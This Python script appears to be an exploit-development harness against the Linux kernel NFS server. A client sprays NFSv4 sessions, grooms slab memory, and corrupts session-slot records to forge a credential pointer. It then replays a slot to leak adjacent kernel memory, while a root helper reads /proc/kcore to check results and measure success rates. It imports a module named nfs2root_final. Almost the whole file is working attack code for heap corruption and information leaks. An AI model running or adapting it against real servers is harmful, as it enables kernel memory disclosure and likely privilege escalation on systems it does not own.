#!/usr/bin/env python3
"""xvm_rate.py -- DECISIVE REMOTENESS TEST: the page-hunt recipe with the
NFS client in a DIFFERENT kernel from the nfsd server.

Ownership note: this is a NEW file.  It imports (never modifies) rate_kestrel,
pd_nova, perm_inst1, watch_agent, nfs2root_final.

Why
---
On a single guest the client's send CPU == the RX CPU, so the nfsd svc_pool
that runs the request is the client's CPU: an unpinned client scatters the
kmalloc-96 / kmalloc-64 allocations over every pool and every per-CPU SLUB,
and the "run of >=3 consecutive live group_infos" (the page-hunt signal)
collapses.  On a real NIC one TCP flow hashes to one RSS entry -> one RX
queue -> one CPU -> one svc_pool -> one CPU's SLUB.  The compact regime is
then *structural*, not something the groom can buy.

This harness reproduces the measured recipe with the client on inst-2
(1 vCPU, own kernel) and the nfsd container on inst-1 (4 vCPU, own kernel):

  client (inst-2)                      server side (inst-1, root)
  ----------------                     ----------------------------
  pre-spray 48 x 42-slot sessions      /proc/kcore ground truth:
  victim: 42 slots, uid 4242+i,          find session, map 42 slots,
  14 gids/slot, unique gid_base          page after each 0xD80/0xDE0
  mark -> arm -> replay                  anchor pair, run_live_vis,
  (21-byte marks only)                   vote_feasible, wide anchors,
                                         armed-slot readback

Two processes, one TCP control channel (newline JSON).  The client never
touches /proc/kcore and the analyser never touches NFS.

usage:
  # inst-1 (server kernel, root)
  sudo python3 experiments/xvm_rate.py srv --listen 0.0.0.0:19999
  # inst-2 (client kernel)
  python3 experiments/xvm_rate.py client 10.0.2.2 12049 --srv 10.0.2.2 19099 \
          --n 40 --json /home/lab/xvm_run1.json
"""
import argparse
import collections
import json
import os
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
for p in (HERE, ROOT):
    if p not in sys.path:
        sys.path.insert(0, p)

DATALEN = 4096
NXT = 0x1D9                      # blob offset of the next physical page
VIS = 0x1000 - NXT               # 3623 visible bytes of the watched page
SLOT, CHUNK = 0x60, 0x40
UID0, NG = 4242, 14
GROUP_INFO = 0xFFFFFE0000000008
ARM_T, ARM_W = 0xDE0, 0xD80


def L(msg=""):
    print(msg, flush=True)


def _js(o):
    if isinstance(o, (bytes, bytearray)):
        return bytes(o).hex()
    return repr(o)


# ---------------------------------------------------------------- transport
def send_msg(fh, obj):
    fh.write((json.dumps(obj, default=_js) + "\n").encode())
    fh.flush()


def recv_msg(fh):
    ln = fh.readline()
    if not ln:
        raise EOFError("control channel closed")
    return json.loads(ln)


# ---------------------------------------------------------- pure blob helpers
def chunk_gis(img, gid0, ngids=NG):
    import watch_agent as W
    out = {}
    for c in range(0x1000 // CHUNK):
        g = W.gi_try(img, c * CHUNK, {gid0: "v"}, ngids)
        if g:
            out[c] = g
    return out


def longest_run(chunks, cmin=0, cmax=64):
    cur, start = 0, None
    bs, bl = None, 0
    for c in range(cmin, cmax):
        if c in chunks:
            if cur == 0:
                start = c
            cur += 1
            if cur > bl:
                bl, bs = cur, start
        else:
            cur = 0
    return bs, bl


def w_vote_base(blob, gid0, truth_base=None, ngids=NG):
    """Leak-only win_base vote (arithmetic identical to rate_kestrel)."""
    import watch_agent as W
    recs, j = [], 0
    while j <= 80:
        r = W.slot_rec(blob, 0x19 + SLOT * j)
        if not r:
            break
        recs.append(r)
        j += 1
    gis = W.gi_scan(blob, {gid0: "v"}, ngids)
    votes = collections.Counter()
    for r in recs:
        i = r["uid"] - UID0
        for g in gis:
            if g["idx"] != i:
                continue
            votes[r["gi"] - g["o"]] += 1
    cand = []
    for wb, nv in votes.most_common():
        off = (wb - 0x47) & 0xFFF
        if off % SLOT:
            continue
        if any((wb + g["o"]) % CHUNK for g in gis):
            continue
        cand.append((wb, nv))
    top = cand[0] if cand else (None, 0)
    return dict(J=len(recs), n_gi=len(gis),
                votes={"%#x" % k: v for k, v in votes.items()},
                cand=cand[:4], agree2=bool(top[1] >= 2),
                top_eq_truth=(top[0] is not None and top[0] == truth_base))


def armed_ok(rec):
    return (rec["seqid"] == 0x532700 and rec["datalen"] == DATALEN
            and rec["opcnt"] == 1 and rec["flags"] == 0x0E
            and rec["uid"] == 0xFFFFFFFF and rec["gid"] == 0xFFFFFFFF
            and rec["gi"] == GROUP_INFO)


def wilson(k, n, z=1.96):
    if n == 0:
        return [0.0, 0.0]
    p = k / n
    d = 1 + z * z / n
    c = p + z * z / (2 * n)
    r = z * ((p * (1 - p) / n + z * z / (4 * n * n)) ** 0.5)
    return [round(100 * (c - r) / d, 1), round(100 * (c + r) / d, 1)]


def pct(k, n):
    return "%.1f%% %s" % (100.0 * k / n, wilson(k, n)) if n else "n/a"


# ================================================================== SERVER
def mode_srv(a):
    import rate_kestrel as RK
    import perm_inst1 as P
    import pd_nova as PN
    import watch_agent as W
    from kcore import KCore

    kc = KCore()
    finder = PN.Finder2(kc)

    class Shim:
        pass
    sh = Shim()
    sh.kc = kc

    def strip(slot):
        return {k: v for k, v in slot.items() if k != "raw"}

    def analysis(req):
        sid = bytes.fromhex(req["sid"])
        n = int(req["n"])
        gid0 = int(req["gid0"])
        bases = {int(b): "v" for b in req.get("bases", [])}
        bases[gid0] = "v"
        t0 = time.time()
        sess = finder.find(sid, n)
        if not sess:
            return {"err": "session not in kcore"}
        m = P.map_slots(kc, sess, n)
        for i, x in enumerate(m):
            x["i"] = i
        live = set(x["gi"] for x in m if x["gi"] > 0xFFF)
        pages = collections.Counter(x["page"] for x in m)
        anchors = RK.Lab.page_anchor_pages(None, m)
        rows, kcwin, prevs = [], [], []
        gpages = collections.Counter(x["gi"] & ~0xFFF for x in m
                                     if x["gi"] > 0xFFF)
        for an in anchors:
            r = RK.page_metrics(sh, gid0, an["page"] + 0x1000, live, bases)
            v = RK.vote_feasible(sh, m, gid0, an)
            v.pop("detail", None)
            r["vote"] = v
            r["slice"] = sorted(set(x["i"] for x in m
                                    if x["page"] == an["page"]))
            rows.append(r)
            kcwin.append(kc.read(an["t"]["addr"] + 0x47, DATALEN).hex())
            prevs.append(RK.page_metrics(sh, gid0, an["page"] - 0x1000, live,
                                         bases))
        import types
        wa = PN.wide_anchors(sh, types.SimpleNamespace(gid0=gid0), m)
        return dict(
            sess=sess, n=n, gid0=gid0,
            slots=[strip(x) for x in m],
            pages={hex(k): v for k, v in pages.items()},
            npages=len(pages),
            anchors=[dict(page=an["page"], w=strip(an["w"]),
                          t=strip(an["t"])) for an in anchors],
            metrics=rows, kcwin=kcwin, wide=wa, prev=prevs,
            gi_pages={hex(k): v for k, v in gpages.items()},
            deltas=sorted({(gpages.most_common(1)[0][0] - sp) // 0x1000
                           for sp in pages}) if gpages else [],
            live=sorted(live),
            secs=round(time.time() - t0, 3))

    def handle(req):
        op = req.get("op")
        if op == "hello":
            return dict(ok=True, kernel=os.uname().release, nproc=os.cpu_count(),
                        segs=[("%#x" % s[0], s[1] - s[0]) for s in kc.segs])
        if op == "analysis":
            return analysis(req)
        if op == "slot":
            return P.read_slot(kc, int(req["addr"]))
        if op == "read":
            return dict(data=kc.read(int(req["addr"]), int(req["n"])).hex())
        return {"err": "bad op %r" % op}

    host, _, port = a.listen.partition(":")
    port = int(port or 19999)
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, port))
    srv.listen(4)
    L("[srv] listening on %s:%d (root=%s)" % (host, port, os.geteuid() == 0))
    while True:
        c, addr = srv.accept()
        L("[srv] client %s:%d" % addr)
        fh = c.makefile("rwb")
        try:
            while True:
                req = recv_msg(fh)
                t0 = time.time()
                try:
                    resp = handle(req)
                except Exception as exc:                        # noqa: BLE001
                    resp = {"err": repr(exc)}
                send_msg(fh, resp)
                if req.get("op") != "slot" and req.get("op") != "read":
                    L("[srv] %s %.2fs %s" % (req.get("op"), time.time() - t0,
                                             resp.get("err", "ok")))
        except (EOFError, ConnectionResetError, BrokenPipeError):
            L("[srv] client gone")
        finally:
            try:
                fh.close()
            except OSError:
                pass
            c.close()


# ================================================================== CLIENT
def mode_client(a):
    import watch_agent as W
    import nfs2root_final as F

    ctl = socket.create_connection((a.srv_host, a.srv_port), 10)
    fh = ctl.makefile("rwb")
    send_msg(fh, {"op": "hello"})
    hello = recv_msg(fh)
    L("[cli] server %s" % hello)

    class ClientLab:
        def __init__(self):
            self.rpc = 0
            self.t0 = time.time()
            self.ch = W.Ch(a.host, a.port, xcheck=False)
            self.ch.carrier = self.ch.create_session(4)
            self.ch.reclaim(self.ch.carrier)
            self.ch.opensid = self.ch.create_session(4)
            W.setup_export(self.ch)
            this = self
            _orig = W.RPC.call

            def counting(self_, body, flavor=F.AUTH_NULL):
                this.rpc += 1
                return _orig(self_, body, flavor)
            W.RPC.call = counting
            L("[P0] up %.0fs carrier=%s"
              % (time.time() - self.t0, self.ch.carrier.hex()[:16]))

        def csess(self, n, ngids=0, gid0=None, uid0=None, prime=True):
            ch = self.ch
            ch.csa[ch.clid] = ch.csa.get(ch.clid, 0) + 1
            st, r, _ = ch.nf.call(F.compound(b"", [F.create_session(
                ch.clid, ch.csa[ch.clid], F.CACHED, n)]))
            st2, ops = F.walk(r)
            if not ops or ops[0][1]:
                raise RuntimeError("CREATE_SESSION(%d) %s" % (n, W.sname(st2)))
            o = ops[0][2]
            sid, mr = r[o:o + 16], F.u32(r, o + 44)
            if uid0 is None:
                uid0 = UID0
            if gid0 is None:
                gid0 = ch.gid_next
                ch.gid_next += max(n, 1) * max(ngids, 1) + 64
                if gid0 > 0xE0000000 or ch.gid_next > 0xE0000000:
                    ch.gid_next = 100
            s = W.Sess(sid, min(mr, n), uid0, gid0, ngids,
                       "%#x@%d" % (gid0, n))
            s.granted = mr
            if ngids:
                ch.gid_bases[gid0] = "%#x" % gid0
            if prime:
                ch.prime(s)
            return s, mr

    lab = ClientLab()
    ch = lab.ch
    if a.warm:
        t0 = time.time()
        warm = []
        for _ in range(a.warm):
            ws, mr = lab.csess(42, ngids=NG)
            warm.append(ws)
        L("[warm] %d x 42-slot sessions (%d slots, %d GIs) %.1fs rpc=%d"
          % (a.warm, a.warm * 42, a.warm * 42 * NG, time.time() - t0, lab.rpc))
    out = dict(meta=dict(host=a.host, port=a.port, srv=hello.get("kernel"),
                         srv_nproc=hello.get("nproc"),
                         client=os.uname().release, nproc=os.cpu_count(),
                         pre=a.pre, nslots=a.nslots, arm=a.arm,
                         n_target=a.n, started=time.strftime("%F %T")),
               rows=[], agg={})
    t_start = time.time()
    fails = 0
    v = 0
    while len(out["rows"]) < a.n and fails < a.n:
        t0, r0 = time.time(), lab.rpc
        try:
            pre_sess = []
            for _ in range(a.pre):
                ps, mr = lab.csess(a.nslots, ngids=NG)
                if mr < a.nslots:
                    raise RuntimeError("pre-spray granted %d" % mr)
                pre_sess.append(ps)
            s, mr = lab.csess(a.nslots, ngids=NG)
            if mr < a.nslots:
                raise RuntimeError("victim granted %d of %d"
                                   % (mr, a.nslots))
            send_msg(fh, {"op": "analysis", "sid": s.sid.hex(), "n": s.n,
                          "gid0": s.gid0,
                          "bases": [int(b) for b in ch.gid_bases]})
            an_resp = recv_msg(fh)
            if an_resp.get("err"):
                raise RuntimeError(an_resp["err"])
            row = build_row(lab, fh, s, an_resp, a, r0)
            row["pre_sessions"] = len(pre_sess)
            out["rows"].append(row)
            v += 1
            L("[v%02d] phase=%s anchors=%d run3=%s joint=%s WIDE: run3(%.0f%%) "
              "joint(%.0f%%) armed=%s/%s  rpc=%d %.1fs"
              % (v, row["phase"], row["anchors"], row["run3"], row["joint"],
                 100 * row["run3_w"], 100 * row["joint_w"],
                 row.get("arm_joint"), row.get("n_armed", "-"),
                 lab.rpc - r0, time.time() - t0))
        except (OSError, RuntimeError, ValueError, struct.error) as exc:
            fails += 1
            L("[v??] ABORT %r (%d)" % (exc, fails))
            time.sleep(0.4)
            continue
        finally:
            with open(a.json, "w") as f:
                json.dump(out, f, indent=1, default=_js)

    n = len(out["rows"])
    rows = out["rows"]
    agg = dict(n=n, fails=fails, pre=a.pre, nslots=a.nslots,
               rpc=lab.rpc, secs=round(time.time() - t_start, 1),
               anchor=sum(1 for r in rows if r["anchors"]),
               run3=sum(1 for r in rows if r["run3"]),
               joint=sum(1 for r in rows if r["joint"]),
               run3_w=sum(1 for r in rows if r["run3_w"]),
               joint_w=sum(1 for r in rows if r["joint_w"]),
               vote2_w=sum(1 for r in rows if r["vote2_w"]),
               arm_run3=sum(1 for r in rows if r.get("arm_run3")),
               arm_joint=sum(1 for r in rows if r.get("arm_joint")),
               armed=sum(r.get("n_armed", 0) for r in rows))
    for k in ("anchor", "run3", "joint", "run3_w", "joint_w", "vote2_w"):
        agg[k + "_pct"] = round(100.0 * agg[k] / n, 1) if n else None
    out["agg"] = agg
    out["finished"] = time.strftime("%F %T")
    with open(a.json, "w") as f:
        json.dump(out, f, indent=1, default=_js)
    L("[agg] n=%d anchors=%d(%s) run3=%d(%s) joint=%d(%s)"
      % (n, agg["anchor"], pct(agg["anchor"], n), agg["run3"],
         pct(agg["run3"], n), agg["joint"], pct(agg["joint"], n)))
    L("[agg] WIDE run3=%d(%s) vote2=%d joint=%d(%s) ARM run3=%d joint=%d/%d"
      % (agg["run3_w"], pct(agg["run3_w"], n), agg["vote2_w"], agg["joint_w"],
         pct(agg["joint_w"], n), agg["arm_run3"], agg["arm_joint"],
         agg["armed"]))
    L("[agg] rpc=%d %.0fs" % (agg["rpc"], agg["secs"]))
    return 0


def build_row(lab, fh, s, an, a, r0):
    """One victim: kcore truth from the server, then arm/replay per proven
    adjacent pair and evaluate the blob (the leak-visible signal)."""
    import watch_agent as W
    import nfs2root_final as F
    ch = lab.ch
    slots, metrics, wide = an["slots"], an["metrics"], an["wide"]
    by_i = {x["i"]: x for x in slots}
    pages = collections.Counter(x["page"] for x in slots)
    rows = []
    for m, kw in zip(metrics, an["kcwin"]):
        kcwin = bytes.fromhex(kw)
        kcg = chunk_gis(kcwin[NXT:], s.gid0)
        m["kc_run_vis"] = longest_run(kcg, 0, VIS // CHUNK)[1]
        m["kc_n_gi"] = len(kcg)
        rows.append(m)
    run3 = any(r["run_live_vis"] >= 3 for r in rows)
    joint = any(r["run_live_vis"] >= 3 and r["vote"]["agree2"]
                and r["vote"]["top_eq_truth"] for r in rows)
    ok_w = [w for w in wide if w["run"] >= 3 and w["agree2"]]
    row = dict(sid=s.sid.hex(), gid0=s.gid0, granted=s.n,
               npages=an["npages"],
               pages={k: v for k, v in an["pages"].items()},
               phase="+".join(str(v) for _, v in
                              sorted(pages.items(), key=lambda kv: -kv[1])[:4]),
               anchors=len(an["anchors"]),
               watched=[m.get("page") for m in rows],
               run3=run3, joint=joint,
               run3_w=any(w["run"] >= 3 for w in wide),
               joint_w=bool(ok_w),
               vote2_w=any(w["agree2"] for w in wide),
               best_wide=(max((w["run"], w["A"]) for w in ok_w)
                          if ok_w else None),
               gi_conc=max(pages.values()) if pages else 0,
               gi_pages=an.get("gi_pages"), deltas=an.get("deltas"),
               prev=[{k: m.get(k) for k in ("run_live_vis", "n_gi", "kind")}
                     for m in an.get("prev", [])],
               metrics=[{k: m.get(k) for k in
                         ("page", "run", "run_vis", "run_live", "run_live_vis",
                          "n_gi", "n_live", "kind", "n_ours_any",
                          "run_any_vis", "kc_run_vis", "kc_n_gi", "slice")}
                        | {"vote": m["vote"]} for m in rows],
               wide=wide[:24],
               rpc=lab.rpc - r0,
               secs=round(time.time() - lab.t0, 1))
    # ---- arm every proven adjacent pair (safety: writer proven from kcore)
    arms = []
    armed_pairs = 0
    for idx, m in enumerate(rows):
        if len(arms) >= a.arm:
            break
        anc = an["anchors"][idx]
        wi, ti = anc["w"]["i"], anc["t"]["i"]
        if wi in [x.get("t") for x in arms]:
            arms.append(dict(skip="writer is an armed successor", w=wi, t=ti))
            continue
        # prove the writer from kcore *before* the first store
        send_msg(fh, {"op": "slot", "addr": anc["w"]["addr"]})
        wrec = recv_msg(fh)
        if wrec.get("gi") == GROUP_INFO:
            arms.append(dict(skip="writer cred is GROUP_INFO", w=wi, t=ti))
            continue
        kcwin = bytes.fromhex(an["kcwin"][idx])
        try:
            ch.store(s, wi, F.corrupt_tag(DATALEN))
            ch.store(s, wi, F.short_tag(GROUP_INFO))
        except (OSError, RuntimeError) as exc:
            arms.append(dict(err=repr(exc), w=wi, t=ti))
            break
        send_msg(fh, {"op": "slot", "addr": anc["t"]["addr"]})
        trec = recv_msg(fh)
        if not armed_ok(trec):
            try:
                ch.store(s, wi, W.Ch.disarm_tag())
            except (OSError, RuntimeError):
                pass
            arms.append(dict(err="arm fields", w=wi, t=ti,
                             st=dict(seqid="%#x" % trec["seqid"],
                                     gi="%#x" % trec["gi"],
                                     datalen=trec["datalen"])))
            continue
        st, blob = ch.replay(s, ti, trec["seqid"])
        try:
            ch.store(s, wi, W.Ch.disarm_tag())
        except (OSError, RuntimeError):
            pass
        if not blob or len(blob) < DATALEN:
            arms.append(dict(err="no blob", st=st, w=wi, t=ti))
            continue
        b = blob[-DATALEN:] if len(blob) > DATALEN else blob
        gch = chunk_gis(b[NXT:], s.gid0)
        run_vis = longest_run(gch, 0, VIS // CHUNK)
        vb = w_vote_base(b, s.gid0, anc["t"]["addr"] + 0x47)
        nd = sum(1 for i in range(DATALEN) if b[i] != kcwin[i])
        arms.append(dict(w=wi, t=ti, st=st, armed=True, blob_eq_kcore=nd == 0,
                         ndiff=nd, kc_run_vis=rows[idx]["kc_run_vis"],
                         run_vis=run_vis[1], n_gi=len(gch),
                         agree2=vb["agree2"], top_eq=vb["top_eq_truth"],
                         J=vb["J"], votes=vb["votes"]))
        armed_pairs += 1
    row["arms"] = arms
    row["n_armed"] = armed_pairs
    row["arm_run3"] = any(x.get("run_vis", 0) >= 3 for x in arms)
    row["arm_joint"] = any(x.get("run_vis", 0) >= 3 and x.get("agree2")
                           and x.get("top_eq") for x in arms)
    return row


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="mode", required=True)
    s = sub.add_parser("srv")
    s.add_argument("--listen", default="0.0.0.0:19999")
    c = sub.add_parser("client")
    c.add_argument("host")
    c.add_argument("port", type=int)
    c.add_argument("--srv", nargs=2, metavar=("HOST", "PORT"),
                   default=["127.0.0.1", "19099"])
    c.add_argument("--warm", type=int, default=100)
    c.add_argument("--pre", type=int, default=48)
    c.add_argument("--nslots", type=int, default=42)
    c.add_argument("--arm", type=int, default=6)
    c.add_argument("--n", type=int, default=40)
    c.add_argument("--json", default="xvm_run.json")
    a = ap.parse_args()
    if a.mode == "srv":
        return mode_srv(a)
    a.srv_host, a.srv_port = a.srv[0], int(a.srv[1])
    return mode_client(a)


if __name__ == "__main__":
    sys.exit(main())
